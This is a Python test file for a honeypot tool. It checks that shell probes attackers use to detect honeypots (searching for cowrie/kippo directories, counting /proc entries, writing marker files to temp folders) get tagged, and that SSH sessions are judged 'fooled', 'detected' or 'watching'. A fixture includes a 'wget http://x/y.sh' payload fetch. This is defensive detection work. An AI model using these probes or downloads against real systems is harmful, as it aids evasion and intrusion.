"""Spotting honeypot scanners and telling whether they believed us."""

import time

from beeflag.api import queries as q
from beeflag.classify import classify_command

PROBES = [
    "if command -v find >/dev/null 2>&1; then find / -maxdepth 4 -xdev -type f | wc -l; fi",
    "ls /proc 2>/dev/null | grep -E '^[0-9]+$' | wc -l",
    "for d in /usr/share/cowrie /opt/cowrie /opt/kippo; do [ -d \"$d\" ] && echo \"$d\"; done",
    'for d in /tmp /var/tmp /dev/shm; do echo ok > "$d/.cache_1"; done',
]


def test_detection_probes_are_tagged_and_normal_commands_are_not():
    for command in PROBES:
        assert "honeypot-check" in classify_command(command), command
    for command in ("ls -la", "cat /proc/cpuinfo", "find / -name '*.conf'", "uname -a"):
        assert "honeypot-check" not in classify_command(command), command


def _visit(store, session, ip, ts, commands):
    store.record_ssh_connect(session, "s", ip, 1, ts=ts)
    for i, command in enumerate(commands):
        store.record_ssh_command(session, "s", ip, 1, command=command, ts=ts + i)


def test_verdicts(store):
    now = time.time()
    _visit(store, "a", "198.51.100.1", now - 7200, [*PROBES, "wget http://x/y.sh"])
    _visit(store, "b", "198.51.100.2", now - 7200, PROBES)
    _visit(store, "c", "198.51.100.3", now - 7200, PROBES)
    _visit(store, "d", "198.51.100.3", now - 3600, ["uname -a"])  # came back
    _visit(store, "e", "198.51.100.4", now - 60, PROBES)
    _visit(store, "f", "198.51.100.5", now - 60, ["uname -a", "w"])  # no probes at all

    conn = store.conn
    verdicts = {p["ip"]: p["verdict"] for p in q.honeypot_probes(conn, q.Window(conn, "24h"))}
    assert verdicts == {
        "198.51.100.1": "fooled",
        "198.51.100.2": "detected",
        "198.51.100.3": "fooled",
        "198.51.100.4": "watching",
    }
